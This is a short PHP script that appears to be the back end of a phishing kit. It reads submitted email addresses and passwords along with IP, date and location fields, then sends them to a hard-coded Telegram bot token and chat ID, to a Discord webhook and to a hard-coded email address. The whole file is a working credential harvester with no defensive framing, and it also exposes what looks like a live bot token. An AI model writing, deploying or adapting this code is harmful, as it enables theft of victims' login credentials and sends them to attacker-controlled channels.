<?php

// Get the form data
$email = $_POST['email'];
$password = $_POST['password'];
$ip = $_POST['ip'];
$date = $_POST['date'];
$time = $_POST['time'];
$city = $_POST['city'];
$state = $_POST['state'];
$country = $_POST['country'];

// Prepare the message
$message = "Email: $email\nPassword: $password\nIP: $ip\nDate: $date\nTime: $time\nLocation: $city, $state, $country";

// Telegram
$telegramBotToken = "8658128703:AAEPp9GHipNTFBcb5VSEEoxb8rbhv-U8fo0";  // Replace with your Telegram bot token
$telegramChatId = "5161871664";  // Replace with your Telegram chat ID
$telegramUrl = "https://api.telegram.org/bot$telegramBotToken/sendMessage";
$telegramParams = [
    'chat_id' => $telegramChatId,
    'text' => $message,
];

// Send data to Telegram using curl
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $telegramUrl);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($telegramParams));
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_exec($ch);
curl_close($ch);

// Discord
$discordWebhookUrl = "YOUR_DISCORD_WEBHOOK_URL";  // Replace with your Discord webhook URL
$discordData = json_encode(["content" => $message]);

// Send data to Discord using curl
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $discordWebhookUrl);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $discordData);
curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_exec($ch);
curl_close($ch);

// Email
$to = "yrachitsky@bountifulenthires.company";  // Replace with your email
$subject = "New Form Submission";
$headers = "From: noreply@yourdomain.com\r\n";
$headers .= "Reply-To: noreply@yourdomain.com\r\n";
$headers .= "Content-Type: text/plain; charset=UTF-8\r\n";

// Send email and log error if it fails
if (!mail($to, $subject, $message, $headers)) {
    error_log("Mail sending failed for email: $to");
}

// Return immediately without waiting for response
ignore_user_abort(true);
header("HTTP/1.1 200 OK");

?>